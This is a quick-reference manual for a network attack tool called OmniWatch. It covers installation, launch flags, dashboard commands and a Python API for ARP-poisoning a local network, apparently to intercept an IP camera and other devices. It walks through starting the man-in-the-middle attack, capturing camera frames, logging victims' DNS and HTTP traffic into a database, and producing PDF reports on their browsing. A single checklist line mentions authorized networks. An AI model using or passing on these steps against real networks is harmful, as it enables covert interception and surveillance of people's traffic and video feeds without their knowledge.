# OmniWatch - Quick Reference Guide

## Installation Quick Steps

```bash
# 1. Install dependencies
sudo apt-get install -y python3 python3-pip macchanger arp-scan nmap

# 2. Install Python packages
cd /opt/omniwatch
sudo pip3 install -r requirements.txt

# 3. Run OmniWatch
sudo python3 main.py
```

## Running OmniWatch

### Basic Launch
```bash
sudo python3 main.py
```

### Auto-start Attack
```bash
sudo python3 main.py --auto-start
```

### Specify Network Interface
```bash
sudo python3 main.py --interface eth0
```

### Manual Target
```bash
sudo python3 main.py --target-ip 192.168.0.100
```

## Dashboard Commands

| Command | Action |
|---------|--------|
| `start` | Begin ARP poisoning attack |
| `stop` | Stop attack, restore network |
| `report` | Generate PDF report |
| `exit` | Shutdown gracefully |
| `Ctrl+C` | Emergency exit |

## Common Operations

### View Network Devices

```bash
# Identify gateway and camera
sudo arp-scan -l

# Or use nmap
sudo nmap -sn 192.168.0.0/24
```

### Check Database

```bash
# Query DNS logs
sqlite3 omniwatch.db "SELECT * FROM dns_queries LIMIT 10;"

# Query HTTP traffic
sqlite3 omniwatch.db "SELECT * FROM http_traffic LIMIT 10;"

# Query top domains
sqlite3 omniwatch.db "SELECT destination_domain, COUNT(*) as count FROM dns_queries GROUP BY destination_domain ORDER BY count DESC LIMIT 20;"
```

### View Logs

```bash
# Real-time log monitoring
tail -f omniwatch.log

# Last 50 lines
tail -50 omniwatch.log

# Search for errors
grep ERROR omniwatch.log
```

### Manage Files

```bash
# View captured frames
ls -lh captures/

# View generated reports
ls -lh reports/

# Database size
du -h omniwatch.db

# Total size
du -sh .
```

## Configuration Changes

### Edit Network Range

```bash
# Edit config.py
sudo nano config.py

# Change:
NETWORK_RANGE = "10.0.0.0/24"  # Your network
SCAN_INTERVAL = 300            # Scan interval in seconds
```

### Adjust ARP Frequency

```python
# In config.py
ARP_PACKET_INTERVAL = 5  # Send every 5 seconds (default: 2)
```

## Troubleshooting Commands

### Check Root Privileges
```bash
sudo id
# Should show uid=0(root)
```

### Test Network Connectivity
```bash
ping 192.168.0.254
ping 192.168.0.100
```

### Check Interface Status
```bash
ip link show
ifconfig eth0
```

### Verify Dependencies
```bash
python3 -c "import scapy, cv2, fpdf, rich; print('OK')"
```

### Test Database
```bash
sqlite3 omniwatch.db ".tables"
```

### Kill Running Processes
```bash
sudo pkill -f "python3 main.py"
```

### Reset Network (Emergency)
```bash
# Restore network after crash
sudo arp -d 192.168.0.254
sudo arp -d 192.168.0.100
sudo echo 0 > /proc/sys/net/ipv4/ip_forward
```

## Performance Monitoring

### Monitor CPU Usage
```bash
top -p $(pgrep -f "python3 main.py")
```

### Monitor Network Traffic
```bash
sudo tcpdump -i eth0 -nn | head -50
```

### Check Memory Usage
```bash
ps aux | grep "python3 main.py"
```

### Monitor Disk Space
```bash
df -h
du -sh omniwatch.db
```

## Python API Quick Reference

### Discover Targets
```python
from discovery import TargetDiscovery

discovery = TargetDiscovery()
discovery.scan_network()
print(discovery.get_gateway())
print(discovery.get_camera())
```

### Start MitM
```python
from mitm_engine import MitMEngine

mitm = MitMEngine("192.168.0.254", "192.168.0.100", "eth0")
mitm.prepare_attack()
mitm.start_poisoning()
```

### Query Database
```python
from analyzer import TrafficDatabase

db = TrafficDatabase()
dns = db.get_dns_queries(hours=24, limit=100)
for query in dns:
    print(f"{query['source_ip']} -> {query['destination_domain']}")
```

### Generate Report
```python
from reporter import PDFReportGenerator
from analyzer import TrafficDatabase

db = TrafficDatabase()
reporter = PDFReportGenerator()
report = reporter.generate_daily_report(
    db.get_devices(),
    db.get_dns_queries(),
    db.get_http_traffic(),
    db.get_top_domains(),
    {'total_devices': 5}
)
print(f"Report saved to: {report}")
```

## File Locations

```
/opt/omniwatch/
├── main.py                 # Entry point
├── config.py              # Configuration
├── omniwatch.db           # Database
├── omniwatch.log          # Application logs
├── reports/               # PDF reports
└── captures/              # Video frames
```

## Common Errors & Solutions

| Error | Solution |
|-------|----------|
| `Permission denied` | Run with `sudo python3 main.py` |
| `ModuleNotFoundError: No module named 'scapy'` | Run `sudo pip3 install -r requirements.txt` |
| `Could not identify camera` | Check if target is online: `ping 192.168.0.100` |
| `Port 554 in use` | Other service using port, check: `sudo lsof -i :554` |
| `Database is locked` | Kill previous instance: `sudo pkill -f "python3 main.py"` |

## Useful One-Liners

```bash
# Show all IP addresses on network
arp -a

# Test ARP poisoning effectiveness
tcpdump -i eth0 -nn "arp"

# Monitor DNS queries in real-time
sudo tcpdump -i eth0 -nn "port 53"

# Check gateway
ip route show default

# Get your MAC address
ip link show | grep "link/ether"

# Test target connectivity
arping -c 5 192.168.0.100

# Kill all Python processes
sudo pkill -9 python3

# Clear ARP cache
sudo ip -s neigh flush all
```

## Security Checklist

- ✅ Always run with `sudo`
- ✅ Only use on authorized networks
- ✅ Stop attack gracefully (Ctrl+C)
- ✅ Check logs for errors: `tail -f omniwatch.log`
- ✅ Monitor network impact with `iftop` or `nethogs`
- ✅ Have a backup restore method ready
- ✅ Test in safe environment first
- ✅ Keep database backups

## Performance Tips

1. **Reduce Scan Frequency**
   ```python
   SCAN_INTERVAL = 600  # Scan every 10 minutes
   ```

2. **Increase ARP Interval**
   ```python
   ARP_PACKET_INTERVAL = 5  # Less network spam
   ```

3. **Database Cleanup**
   ```bash
   sqlite3 omniwatch.db "DELETE FROM dns_queries WHERE datetime(created_at) < datetime('now', '-7 days');"
   ```

4. **Limit Frame Capture**
   ```python
   FRAME_CAPTURE_INTERVAL = 5  # Every 5 seconds
   ```

## Deployment Checklist

- [ ] System updated: `sudo apt-get update && upgrade`
- [ ] Dependencies installed: `apt-get install...`
- [ ] Python packages installed: `pip3 install -r requirements.txt`
- [ ] Permissions set: `chmod +x main.py`
- [ ] Network configured: `config.py` updated
- [ ] Test run successful: `sudo python3 main.py`
- [ ] Database created: `omniwatch.db` exists
- [ ] Logs generated: `omniwatch.log` exists
- [ ] Reports directory ready: `reports/` created
- [ ] Captures directory ready: `captures/` created

## Support Resources

- **README.md** - Comprehensive documentation
- **INSTALL.md** - Detailed installation guide
- **MODULE_REF.md** - Complete API reference
- **config.py** - All configuration options
- **omniwatch.log** - Application logs
- **omniwatch.db** - SQLite database with analysis data

---

**OmniWatch Quick Reference** - v1.0
Save this file and refer back for common operations!
